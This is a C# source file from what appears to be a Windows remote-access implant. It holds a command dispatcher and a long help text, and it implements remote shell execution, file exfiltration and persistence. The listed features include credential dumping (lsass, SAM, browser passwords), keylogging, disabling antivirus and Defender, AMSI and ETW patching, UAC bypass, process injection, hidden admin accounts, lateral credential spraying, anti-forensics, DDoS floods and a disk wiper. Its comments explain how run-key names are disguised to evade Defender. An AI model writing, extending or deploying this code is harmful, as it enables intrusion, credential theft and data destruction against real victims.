// 自动拆分自 YjAgent.cs（1.0.7）
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public partial class Executor
    {
        public string Cwd = Environment.CurrentDirectory;
        // 流的权威登记表在 Agent 的 StreamSlot 里，这里不放第二份。
        // 裸 Dictionary 被多线程无锁读写会让内部桶链断裂，出现死循环或
        // IndexOutOfRangeException，表现为 CPU 100% 卡死或流功能随机失效。
        // 指回宿主 Agent：sleep 命令要改运行中的轮询间隔，字段在实例上。
        public Agent Owner;

        // 传输层失败标志：emit 发送失败时置位，长循环类命令（download /
        // cat / shell 流式回传）据此提前退出，不再往断掉的通道里灌数据。
        // 每条任务开始时由 ExecTask 清零，任务内单线程读写，无需加锁。
        public bool emitFailed = false;

        // emit 签名与 Python 版一致: (data, eof, status)
        public delegate void EmitFn(byte[] data, bool eof, int status);

        static byte[] Utf8(string s) { return Encoding.UTF8.GetBytes(s); }

        static object Arg(Dictionary<string, object> a, string k, object dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v;
            return dflt;
        }

        static string SArg(Dictionary<string, object> a, string k, string dflt)
        {
            object v = Arg(a, k, null);
            if (v == null) return dflt;
            return v.ToString();
        }

        static int IArg(Dictionary<string, object> a, string k, int dflt)
        {
            object v = Arg(a, k, null);
            if (v == null) return dflt;
            try { return Convert.ToInt32(v); } catch (Exception) { return dflt; }
        }

        static bool BArg(Dictionary<string, object> a, string k, bool dflt)
        {
            object v = Arg(a, k, null);
            if (v == null) return dflt;
            try { return Convert.ToBoolean(v); } catch (Exception) { return dflt; }
        }

        public void Run(string cmd, Dictionary<string, object> args, EmitFn emit)
        {
            try
            {
                switch (cmd)
                {
                    case "shell": CmdShell(args, emit); return;
                    case "ls": CmdLs(args, emit); return;
                    case "cd": CmdCd(args, emit); return;
                    case "pwd": emit(Utf8(Cwd), true, 0); return;
                    case "cat": CmdCat(args, emit); return;
                    case "download": CmdDownload(args, emit); return;
                    case "grab": Recon.Grab(Cwd, args, emit); return;
                    case "collect": Recon.Collect(Cwd, args, emit); return;
                    case "upload": CmdUpload(args, emit); return;
                    case "rm": CmdRm(args, emit); return;
                    case "mkdir": CmdMkdir(args, emit); return;
                    case "ps": CmdPs(args, emit); return;
                    case "sysinfo": CmdSysinfo(args, emit); return;
                    case "env": CmdEnv(args, emit); return;
                    case "persist": CmdPersist(args, emit); return;
                    case "evtpersist": PersistEvent.Cmd(args, emit); return;
                    case "unpersist": CmdUnpersist(args, emit); return;
                    case "hide": CmdHide(args, emit); return;
                    case "usb": CmdUsb(args, emit); return;
                    case "packinfo": CmdPackinfo(args, emit); return;
                    case "sleep": CmdSleep(args, emit); return;
                    case "profile": CmdProfile(args, emit); return;
                    case "screenshot": CmdScreenshot(args, emit); return;
                    // ---- 对抗层 ----
                    case "evasion": Evasion.CmdE1(Cwd, args, emit); return;
                    case "amsi": Evasion.CmdG1(Cwd, args, emit); return;
                    case "unhook": Evasion.CmdE2(Cwd, args, emit); return;
                    case "blockdlls": Evasion.CmdE3(Cwd, args, emit); return;
                    case "antidump": Evasion.CmdE4(Cwd, args, emit); return;
                    // ---- 对抗层第二批 ----
                    // clean（痕迹清理）已从命令表移除，与 forensic 同理：
                    // 它现在只在 selfdestruct 与 AutoOps 内部执行。
                    case "sticky": EvasionDeep.Xc(Cwd, args, emit); return;
                    case "wmipersist": EvasionDeep.Xd(Cwd, args, emit); return;
                    case "asetup": EvasionDeep.Xe(Cwd, args, emit); return;
                    case "fodhelper": EvasionDeep.Xf(Cwd, args, emit); return;
                    case "comhijack": EvasionDeep.Xg(Cwd, args, emit); return;
                    case "selfdel": EvasionDeep.Xh(Cwd, args, emit); return;
                    case "inject": EvasionDeep.Xi(Cwd, args, emit); return;
                    case "ppid": EvasionDeep.Xj(Cwd, args, emit); return;
                    case "masq": EvasionDeep.Xk(Cwd, args, emit); return;
                    case "mask": EvasionDeep.X6(Cwd, args, emit); return;
                    case "hv": EvasionDeep.X7(Cwd, args, emit); return;
                    case "hwbp": EvasionDeep.X8(Cwd, args, emit); return;
                    case "windbg": EvasionDeep.X9(Cwd, args, emit); return;
                    case "vs": EvasionDeep.XA(Cwd, args, emit); return;
                    // ---- 对抗层第三批 ----
                    case "etwall": CmdEtwAll(emit); return;
                    case "pebmask": CmdPebMask(args, emit); return;
                    case "memhide": MemHide.Cmd(args, emit); return;
                    case "loot": Post.Cmd(args, emit); return;
                    case "syscall": Spoof.Cmd(args, emit); return;
                    case "kernel": Kernel.Cmd(args, emit); return;
                    case "lsassdump": CmdLsassDump(args, emit); return;
                    case "samdump": CmdSamDump(args, emit); return;
                    case "wdigest": CmdWdigest(args, emit); return;
                    case "keylog": CmdKeylog(args, emit); return;
                    case "clipmon": CmdClipMon(args, emit); return;
                    case "adduser": CmdAddUser(args, emit); return;
                    case "rmusr": CmdDelUser(args, emit); return;
                    case "rdp": CmdRdp(args, emit); return;
                    case "stealtoken": CmdStealToken(args, emit); return;
                    case "privs": CmdPrivs(emit); return;
                    case "avscan": CmdAvScan(emit); return;
                    case "avkill": CmdAvKill(args, emit); return;
                    case "defenderkill": CmdDefenderKill(args, emit); return;
                    // ---- 对抗层第四批 ----
                    case "pslog": CmdY1(args, emit); return;
                    case "amsiprov": CmdY2(args, emit); return;
                    case "apc": CmdY3(args, emit); return;
                    // forensic（反取证）已从命令表移除：
                    // 它现在只作为 selfdestruct 与 AutoOps 的内部步骤执行，
                    // 操作员不再能单独下发，少一条可被审计的显式清痕迹动作。
                    case "fw": CmdY5(args, emit); return;
                    // ---- 对抗层第五批：内存执行 / 镂空 / 无文件 PS / 浏览器密码 ----
                    case "memexec": CmdZ1(args, emit); return;
                    case "hollow": CmdZ2(args, emit); return;
                    case "psh": CmdZ3(args, emit); return;
                    case "browserpass": CmdZ4(args, emit); return;
                    case "scrun": CmdZ5(args, emit); return;
                    case "help": emit(Utf8(HelpText), true, 0); return;
                    case "kill": Program.DisarmWatchdog(); if (Owner != null) Owner.TerminateAllTerms(); emit(Utf8("bye"), true, 0); Environment.Exit(0); return;
                    case "selfdestruct": CmdSelfDestruct(args, emit); return;
                    // ---- 能力包命令（编进产物，不依赖运行时注入）----
                    case "extend": emit(Utf8(Packs.Describe()), true, 0); return;
                    case "portscan": Packs.PortScan(Cwd, args, emit); return;
                    case "arp": Packs.Arp(Cwd, args, emit); return;
                    case "netstat": Packs.Netstat(Cwd, args, emit); return;
                    case "route": Packs.Route(Cwd, args, emit); return;
                    case "wifi": Packs.Wifi(Cwd, args, emit); return;
                    case "cmdkey": Packs.Cmdkey(Cwd, args, emit); return;
                    case "browser": Packs.Browser(Cwd, args, emit); return;
                    case "vpn":
                    case "sshkeys":
                    case "email":
                    case "secrets":
                    case "credall":
                    case "mailtest":
                    case "sshcheck": CredsExtra.Cmd(cmd, Cwd, args, emit); return;
                    case "av": Packs.Av(Cwd, args, emit); return;
                    case "firewall": Packs.Firewall(Cwd, args, emit); return;
                    case "defender": Packs.Defender(Cwd, args, emit); return;
                    case "exclude": Packs.Exclude(Cwd, args, emit); return;
                    case "msgbox": Packs.Msgbox(Cwd, args, emit); return;
                    case "open": Packs.Open(Cwd, args, emit); return;
                    case "wallpaper": Packs.Wallpaper(Cwd, args, emit); return;
                    case "lan": Packs.Lan(Cwd, args, emit); return;
                    case "smb": Packs.Smb(Cwd, args, emit); return;
                    case "lateral": Lateral.Cmd(Cwd, args, emit); return;
                    case "regread": Packs.RegRead(Cwd, args, emit); return;
                    case "regwrite": Packs.RegWrite(Cwd, args, emit); return;
                    case "regdel": Packs.RegDel(Cwd, args, emit); return;
                    // ---- 压测与破坏性载荷（独立文件 YjStress.cs）----
                    case "flood": Stress.Flood(Cwd, args, emit); return;
                    case "wipe": Stress.Wipe(Cwd, args, emit); return;
                    default:
                        emit(Utf8("未知命令: " + cmd +
                                  "（输入 help 查看全部命令；C# 轨能力已全部内置，无需下发能力包）"), true, 3);
                        return;
                }
            }
            catch (Exception ex)
            {
                try { emit(Utf8("错误: " + ex.GetType().Name + ": " + ex.Message), true, 3); }
                catch (Exception) { }
            }
        }

        public const string HelpText =
            "倚天剑 C# 原生植入体 · 命令参考\n" +
            "============================================================\n" +
            "基本操作\n" +
            "  sysinfo | ps | env | pwd            主机 / 进程 / 环境 / 当前目录\n" +
            "  profile                              环境画像（安全产品/VM/建议 JSON）\n" +
            "  ls   path=<目录>        列目录\n" +
            "  cd   path=<目录>        切换目录\n" +
            "  cat  path=<文件>        读文件\n" +
            "  download path=<文件>    下载到服务端 loot\n" +
            "  grab patterns=<glob> [root=<目录>] [max_mb=50] [depth=6]\n" +
            "                          按通配符批量打包成 zip 并回传\n" +
            "  upload path=<目标> data=<内容>      上传文件\n" +
            "  rm   path=<路径>        删除\n" +
            "  mkdir path=<目录>       建目录\n" +
            "  shell cmd=\"<命令行>\" [timeout=]    执行命令（流式回传）\n" +
            "  screenshot [screen=<序号>]          截屏（返回 PNG 二进制）\n" +
            "  sleep [sleep=<秒>] [jitter=<0-99>]  查看 / 动态调整轮询间隔\n" +
            "  usb  poll=<秒>          U 盘插入监控，自动投放\n" +
            "  packinfo                构建信息\n" +
            "  selfdestruct            自毁（拆驻留 + 清痕迹 + 删自身）\n" +
            "  kill                    断开并退出\n" +
            "------------------------------------------------------------\n" +
            "信息收集\n" +
            "  collect [scope=basic|all|creds]  主机/软件/自启动/服务/USB/凭据\n" +
            "  portscan [host=IP] [ports=21,80,445]   端口扫描（host 留空扫本机 /24）\n" +
            "  lan                                    扫本机 /24 存活主机\n" +
            "  arp | netstat | route                  网络信息\n" +
            "  wifi | cmdkey | browser                WiFi 密码 / 凭据 / 浏览器数据\n" +
            "  vpn | sshkeys | email | secrets        OpenVPN / SSH 密钥 / 邮箱 / 本地凭据文件\n" +
            "  credall                                以上凭据一键汇总（JSON）\n" +
            "  mailtest host=<imap/pop/smtp> user=<账号> pass=<密码> [proto=] [port=] [ssl=]\n" +
            "                                          验证邮箱账号密码登录（IMAP/POP3/SMTP）\n" +
            "  sshcheck host=<主机> user=<用户> [key=<私钥>] [pass=<密码>] [port=22]\n" +
            "                                          验证 SSH 私钥（ssh）或口令（plink）登录\n" +
            "  smb host=<IP> user=<用户> pass=<密码>  凭据复用 + 远程计划任务\n" +
            "  lateral [hosts=IP,...] [creds=u:p;...] [method=auto|schtasks|sc|wmi]\n" +
            "                                          445 探测 + 凭据喷洒 + SMB 投放\n" +
            "  regread|regwrite|regdel key=<路径> [name=<名>] [value=<值>]\n" +
            "------------------------------------------------------------\n" +
            "凭据获取（需管理员，拿到的都是硬证据）\n" +
            "  lsassdump [path=]        comsvcs MiniDump 转储 lsass 内存\n" +
            "                           之后本地 mimikatz sekurlsa::minidump 解明文\n" +
            "  samdump [dir=]           reg save SAM/SYSTEM/SECURITY 三个 hive\n" +
            "                           之后本地 secretsdump.py 出全部 NTLM 哈希\n" +
            "  wdigest [action=on|off]  打开 WDigest 明文缓存（需用户重新登录才生效）\n" +
            "  keylog [seconds=60] [path=]   轮询键盘记录，按窗口标题分段\n" +
            "  clipmon [seconds=60] [path=]  剪贴板监控，抓复制粘贴的密码/密钥\n" +
            "  browserpass [browser=all|chrome|edge]  浏览器保存的密码解密成明文\n" +
            "                           DPAPI 取 key + AES-256-GCM 解，无需驱动\n" +
            "------------------------------------------------------------\n" +
            "提权 · 注入 · 执行\n" +
            "  stealtoken [pid=] [cmd=] 从 SYSTEM 进程复制 token 起进程，一步到 SYSTEM\n" +
            "  fodhelper [action=add|del] [cmd=<路径>]\n" +
            "                           fodhelper UAC 绕过，无弹窗拿高完整性\n" +
            "  inject pid=<PID> [dll=<路径> | sc=<base64>]\n" +
            "                           跨进程注入：DLL 或 shellcode\n" +
            "  ppid [exe=<路径>] [parent=explorer.exe]\n" +
            "                           父进程伪造，进程树里看不出是本马拉起\n" +
            "  apc pid= [dll=|sc=]      APC 注入：不建远程线程，走目标线程的可警报等待\n" +
            "  memexec b64=|path= [args=] [run=true]  .NET 程序集直接加载进内存执行\n" +
            "                           全程不落盘，小马只带核心、功能按需加载\n" +
            "  hollow b64=|path= [host=] [args=] [wait=4000]\n" +
            "                           进程镂空：完整 PE 塞进宿主进程跑，不建远程线程\n" +
            "                           绕开 CreateRemoteThread 检测点；返回退出码即证成败\n" +
            "                           退出码 0xC0000005=重定位/导入没修好，0xC0000142=缺 DLL\n" +
            "  psh script=\"<脚本>\" [timeout=]  无文件 PowerShell（-EncodedCommand）\n" +
            "                           命令行审计只看到 base64，看不到明文脚本\n" +
            "  scrun sc=<base64> [wait=3000]  在本进程内存里执行一段 shellcode\n" +
            "------------------------------------------------------------\n" +
            "账户与远程入口\n" +
            "  adduser user= pass= [hide=true]  建管理员账户并从登录界面隐藏\n" +
            "  rmusr user=              删除账户 + 清隐藏项\n" +
            "  rdp [action=on|off]      开远程桌面 + 关 NLA + 放行防火墙 + 加用户组\n" +
            "  comhijack [action=add|del] [clsid=<CLSID>] [dll=<路径>]\n" +
            "                           HKCU 下伪造 COM 类，劫持系统加载的组件\n" +
            "------------------------------------------------------------\n" +
            "干扰与演示\n" +
            "  msgbox text=<内容> | open url=<地址> | wallpaper path=<图片>\n" +
            "------------------------------------------------------------\n" +
            "压测（仅授权环境，控制台有可视化面板可全机群发）\n" +
            "  flood kind=<udp|syn|tls|conn|http|slow> host=<目标> port=<端口>\n" +
            "        [threads=8] [sec=60] [pps=0] [size=1024] [spoof=true]\n" +
            "        [hold=false] [path=/] [post=false]\n" +
            "    udp   UDP 直洪，压带宽与网卡软中断\n" +
            "    syn   raw socket SYN（伪造源需 Linux 节点，Windows 内核会丢弃）\n" +
            "    tls   ClientHello 洪水，逼服务端做私钥签名，CPU 压迫最高\n" +
            "    conn  完整三次握手后立即 RST；hold=true 时挂住占 fd\n" +
            "    http  keep-alive HTTP 洪水，随机 UA/路径；post=true 为 RUDY 变体\n" +
            "    slow  Slowloris，几十条连接占满 worker，几乎零带宽\n" +
            "  硬上限 threads<=256 sec<=3600 pps<=500000，超限直接拒绝不静默收敛\n" +
            "  wipe  mode=<probe|fast|mbr|vss|bcd|files|all> token=<令牌>\n" +
            "        不可逆破坏性载荷。令牌 = WIPE- + 本机 host_uid 前 8 位（见 packinfo），\n" +
            "        每台机器不同；令牌不符一律拒绝执行。\n" +
            "        probe= 只读体检：管理员/物理盘可写性/引导文件/卷影/WinRE，不改数据\n" +
            "        fast = mbr+vss+bcd，秒级，重启即报废（首选）\n" +
            "        mbr  = 锁定卸载卷后覆写物理盘前后各 34 扇区（MBR+GPT 主/备分区表）\n" +
            "        vss  = 删全部卷影副本 + 删备份编录（断掉回滚路径）\n" +
            "        bcd  = 毁引导配置 + 关 WinRE + 覆写删除 bootmgr/BCD/winload/ntoskrnl\n" +
            "        files= 用户目录与所有固定盘三遍覆写（慢，几十万文件）\n" +
            "        all  = fast + files\n" +
            "------------------------------------------------------------\n" +
            "环境研判（只读，不改动任何东西）\n" +
            "  hv                       虚拟化综合判定（固件串 + 驱动服务 + 设备对象）\n" +
            "  hwbp                     硬件断点检测（DR0~DR3）\n" +
            "  windbg                   调试器窗口类名枚举\n" +
            "  vs                       虚拟化设备与驱动服务明细\n" +
            "------------------------------------------------------------\n" +
            "临时静默\n" +
            "  mask [seconds=60]        静默休眠：期间敏感密钥在内存中处于加密态\n" +
            "============================================================\n" +
            "以下功能上线即自动执行，无需下发命令（故不再列在上面）：\n" +
            "  · 环境自检 + 调试器 / 虚拟机 / 沙箱门禁\n" +
            "  · AMSI / ETW 进程内补丁、ntdll unhook、blockdlls、镜像头清零\n" +
            "  · PEB 伪装（进程名 / 命令行显示为 svchost）、11 项特权提升\n" +
            "  · 迁移到隐藏目录 + HKCU\\Run 自启 + 启动目录副本\n" +
            "  · WMI 永久订阅 / Active Setup / IFEO 粘滞键 三路后备驻留\n" +
            "  · 伪装副本（LAppData\\Microsoft\\Windows\\Caches）+ 时间戳对齐\n" +
            "  · 杀软枚举、Defender 排除本文件、full 级关实时保护\n" +
            "  · PowerShell 三类日志关闭、AMSI Provider 注销\n" +
            "  · 反取证：Amcache / ShimCache / Prefetch / UserAssist / Recent / 事件日志\n" +
            "  这些动作的旧命令（evasion / amsi / persist / hide / avscan …）仍然可用，\n" +
            "  只在复查或补做时手动下发，故不在此处逐条列出。\n" +
            "============================================================\n";

        // ----------------------------------------------------------- shell --
        void CmdShell(Dictionary<string, object> args, EmitFn emit)
        {
            string line = SArg(args, "cmd", "");
            if (line.Length == 0) { emit(new byte[0], true, 0); return; }
            int timeout = IArg(args, "timeout", 0);
            var psi = new ProcessStartInfo(Environment.GetEnvironmentVariable("COMSPEC") ?? "cmd.exe",
                                           "/c " + line);
            psi.UseShellExecute = false;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            psi.CreateNoWindow = true;
            psi.WorkingDirectory = Cwd;
            using (var p = new Process())
            {
                p.StartInfo = psi;
                p.Start();
                var errTask = Evasion.Bg(delegate ()
                {
                    try
                    {
                        byte[] buf = new byte[4096];
                        int n;
                        while ((n = p.StandardError.BaseStream.Read(buf, 0, buf.Length)) > 0)
                        {
                            byte[] c = new byte[n];
                            Buffer.BlockCopy(buf, 0, c, 0, n);
                            emit(c, false, 0);
                        }
                    }
                    catch (Exception) { }
                }, "yj-err");
                errTask.Start();
                var start = DateTime.UtcNow;
                byte[] rb = new byte[4096];
                while (true)
                {
                    int n;
                    try { n = p.StandardOutput.BaseStream.Read(rb, 0, rb.Length); }
                    catch (Exception) { break; }
                    if (n <= 0)
                    {
                        if (p.HasExited) break;
                        Thread.Sleep(50);
                        continue;
                    }
                    byte[] c = new byte[n];
                    Buffer.BlockCopy(rb, 0, c, 0, n);
                    emit(c, false, 0);
                    if (timeout > 0 && (DateTime.UtcNow - start).TotalSeconds > timeout)
                    {
                        try { p.Kill(); } catch (Exception) { }
                        emit(Utf8("\n[超时终止]\n"), false, 0);
                        break;
                    }
                }
                try { p.WaitForExit(2000); } catch (Exception) { }
            }
            emit(new byte[0], true, 0);
        }

        // -------------------------------------------------------- 文件系统 --
        void CmdLs(Dictionary<string, object> args, EmitFn emit)
        {
            string path = SArg(args, "path", Cwd);
            var sb = new StringBuilder();
            try
            {
                foreach (string name in Directory.GetFileSystemEntries(path))
                {
                    try
                    {
                        var di = new DirectoryInfo(name);
                        var fi = new FileInfo(name);
                        bool isDir = (File.GetAttributes(name) & FileAttributes.Directory) != 0;
                        long size = isDir ? 0 : fi.Length;
                        DateTime mt = isDir ? di.LastWriteTime : fi.LastWriteTime;
                        sb.Append(isDir ? "d " : "- ")
                          .Append(size.ToString().PadLeft(10)).Append("  ")
                          .Append(mt.ToString("yyyy-MM-dd HH:mm")).Append("  ")
                          .Append(Path.GetFileName(name)).Append("\n");
                    }
                    catch (Exception) { sb.Append("?  ").Append(name).Append("\n"); }
                }
            }
            catch (Exception ex) { emit(Utf8("ls 失败: " + ex.Message), true, 3); return; }
            emit(Utf8(sb.ToString()), true, 0);
        }

        void CmdCd(Dictionary<string, object> args, EmitFn emit)
        {
            string path = SArg(args, "path", ".");
            try
            {
                string full = Path.GetFullPath(path);
                Directory.SetCurrentDirectory(full);
                Cwd = full;
                emit(Utf8(Cwd), true, 0);
            }
            catch (Exception ex) { emit(Utf8("cd 失败: " + ex.Message), true, 3); }
        }

        void CmdCat(Dictionary<string, object> args, EmitFn emit)
        {
            string path = SArg(args, "path", "");
            try
            {
                using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                {
                    byte[] buf = new byte[48 * 1024];
                    int n;
                    while ((n = fs.Read(buf, 0, buf.Length)) > 0)
                    {
                        byte[] c = new byte[n];
                        Buffer.BlockCopy(buf, 0, c, 0, n);
                        emit(c, false, 0);
                    }
                }
                emit(new byte[0], true, 0);
            }
            catch (Exception ex) { emit(Utf8("读取失败: " + ex.Message), true, 3); }
        }

        void CmdDownload(Dictionary<string, object> args, EmitFn emit)
        {
            string path = SArg(args, "path", "");
            try
            {
                using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                {
                    // size 必须取自已打开的文件流，不能用 FileInfo.Length。
                    // FileInfo 在打开前取值，随后文件可能被追加或截断（日志、
                    // 数据库、正在下载的文件都这样），实际字节数与声明值不符；
                    // transfer.py 只在 body 为空且 size 非 0 时抛错，长度不匹配
                    // 不校验，静默落盘成截断文件。
                    long total = fs.Length;
                    emit(Utf8("{\"name\":\"" + Util.JsonEscape(Path.GetFileName(path)) +
                              "\",\"size\":" + total + "}\n"), false, 0);

                    byte[] buf = new byte[48 * 1024];
                    int n;
                    long sent = 0;
                    while ((n = fs.Read(buf, 0, buf.Length)) > 0)
                    {
                        byte[] c = new byte[n];
                        Buffer.BlockCopy(buf, 0, c, 0, n);
                        emit(c, false, 0);
                        sent += n;
                        // 通道已断就立刻停：继续读只会把剩余分片全丢在
                        // 一个发不出去的 emit 里，白白耗掉整个文件的时间。
                        if (emitFailed) break;
                    }
                    if (emitFailed)
                    {
                        emit(Utf8("下载中断：通道已断开，已发送 " + sent + "/" + total + " 字节"),
                             true, 3);
                        return;
                    }
                    // 读到的字节数与声明不符时明确告知，不要让它静默通过
                    if (sent != total)
                        emit(Utf8("\n[警告] 文件在传输过程中被修改：声明 " + total +
                                  " 字节，实际发出 " + sent + " 字节"), false, 0);
                }
                emit(new byte[0], true, 0);
            }
            catch (Exception ex) { emit(Utf8("下载失败: " + ex.Message), true, 3); }
        }

        void CmdUpload(Dictionary<string, object> args, EmitFn emit)
        {
            string path = SArg(args, "path", "");
            byte[] data = Arg(args, "data", new byte[0]) as byte[];
            if (data == null)
            {
                string s = Arg(args, "data", "") as string;
                // Python 侧用 latin-1 传递二进制，等价于按字节直取
                data = s == null ? new byte[0] : Encoding.GetEncoding(28591).GetBytes(s);
            }
            try
            {
                string dir = Path.GetDirectoryName(Path.GetFullPath(path));
                if (!string.IsNullOrEmpty(dir)) Directory.CreateDirectory(dir);

                // 必须走「临时文件 + 原子替换」。
                // File.WriteAllBytes 用 FileMode.Create，先把目标截断成 0 字节
                // 再写。随后磁盘满 / 配额超限 / 杀软锁文件导致写入中途失败时，
                // 异常被下面 catch 报「上传失败」，但磁盘上留下 0 字节或半截
                // 文件，原文件已不可恢复。
                string tmp = path + ".yjtmp";
                try
                {
                    File.WriteAllBytes(tmp, data);
                    if (File.Exists(path))
                    {
                        // File.Replace 在同一卷上是原子的；失败（跨卷/权限）退回 Move
                        try { File.Replace(tmp, path, null); }
                        catch (Exception) { File.Delete(path); File.Move(tmp, path); }
                    }
                    else File.Move(tmp, path);
                }
                catch (Exception)
                {
                    try { if (File.Exists(tmp)) File.Delete(tmp); } catch (Exception) { }
                    throw;
                }
                emit(Utf8("已写入 " + path + " (" + data.Length + " 字节)"), true, 0);
            }
            catch (Exception ex) { emit(Utf8("上传失败: " + ex.Message), true, 3); }
        }

        void CmdRm(Dictionary<string, object> args, EmitFn emit)
        {
            string path = SArg(args, "path", "");
            try
            {
                if ((File.GetAttributes(path) & FileAttributes.Directory) != 0)
                    Directory.Delete(path, true);
                else
                    File.Delete(path);
                emit(Utf8("已删除"), true, 0);
            }
            catch (Exception ex) { emit(Utf8("删除失败: " + ex.Message), true, 3); }
        }

        void CmdMkdir(Dictionary<string, object> args, EmitFn emit)
        {
            try
            {
                Directory.CreateDirectory(SArg(args, "path", ""));
                emit(Utf8("已创建"), true, 0);
            }
            catch (Exception ex) { emit(Utf8("创建失败: " + ex.Message), true, 3); }
        }

        // ------------------------------------------------------------- 侦察 --
        void CmdPs(Dictionary<string, object> args, EmitFn emit)
        {
            emit(Utf8(Util.RunCapture("tasklist.exe", "/fo csv /nh", 15000)), true, 0);
        }

        void CmdSysinfo(Dictionary<string, object> args, EmitFn emit)
        {
            var sb = new StringBuilder();
            sb.Append("{\n");
            sb.Append("  \"hostname\": \"").Append(Util.JsonEscape(Environment.MachineName)).Append("\",\n");
            sb.Append("  \"username\": \"").Append(Util.JsonEscape(Util.UserName())).Append("\",\n");
            sb.Append("  \"os\": \"").Append(Util.JsonEscape(Environment.OSVersion.ToString())).Append("\",\n");
            sb.Append("  \"arch\": \"").Append(Environment.Is64BitProcess ? "x86_64" : "x86").Append("\",\n");
            sb.Append("  \"pid\": ").Append(Process.GetCurrentProcess().Id).Append(",\n");
            sb.Append("  \"runtime\": \".NET ").Append(Environment.Version).Append("\",\n");
            sb.Append("  \"cwd\": \"").Append(Util.JsonEscape(Cwd)).Append("\",\n");
            sb.Append("  \"ip\": \"").Append(Util.PrimaryIp()).Append("\",\n");
            sb.Append("  \"cpu\": \"").Append(Util.JsonEscape(Environment.GetEnvironmentVariable("PROCESSOR_IDENTIFIER") ?? "")).Append("\",\n");
            sb.Append("  \"ver\": \"").Append(Cfg.Ver).Append("\"\n");
            sb.Append("}\n");
            emit(Utf8(sb.ToString()), true, 0);
        }

        void CmdEnv(Dictionary<string, object> args, EmitFn emit)
        {
            var sb = new StringBuilder("{\n");
            bool first = true;
            foreach (DictionaryEntry kv in Environment.GetEnvironmentVariables())
            {
                if (!first) sb.Append(",\n");
                first = false;
                sb.Append("  \"").Append(Util.JsonEscape(kv.Key.ToString())).Append("\": \"")
                  .Append(Util.JsonEscape(kv.Value == null ? "" : kv.Value.ToString())).Append("\"");
            }
            sb.Append("\n}\n");
            emit(Utf8(sb.ToString()), true, 0);
        }

        // ------------------------------------------------------------- 驻留 --
        const string RunKey = @"Software\Microsoft\Windows\CurrentVersion\Run";

        // 启动项名字由 build_id 派生：对同一载荷恒定，跨载荷不同。
        //
        // 不能写死 "WindowsSecurityHealth"：Defender 的 Vigorf.A 把
        // 「HKCU\Run\WindowsSecurityHealth 指向 %APPDATA% 下的可执行文件」
        // 当成完整特征，命中即连同文件隔离。
        // 也不能每次进程启动随机：原进程写一个名字、迁移后的副本再写一个，
        // 两代之后 HKCU\Run 里挂着 2~6 条指向同一文件的项，既是取证线索，
        // unpersist 也清不干净。
        //
        // 声明顺序：C# 静态字段初始化器按书写顺序执行，RunName 必须写在
        // RunNames 之后。反过来 RunNames 还是 null，异常被 catch 吞掉后退化成
        // "SecurityHealth" + GetHashCode()，键名变成 SecurityHealth-1204450737
        // 这种带负号的怪样子，比固定名更显眼。
        static readonly string[] RunNames = {
            "SecurityHealth", "WindowsDefender", "RealtekAudioService",
            "NVIDIAOverlay", "IntelGraphicsCmd", "AdobeUpdateSvc",
            "OneDriveSync", "TeamsMachineInstaller", "SpotifyWebHelper",
            "CCleanerMonitoring", "DiscordUpdate", "SteamClientWebHelper",
        };

        static readonly string RunName = PickRunName();

    }
}
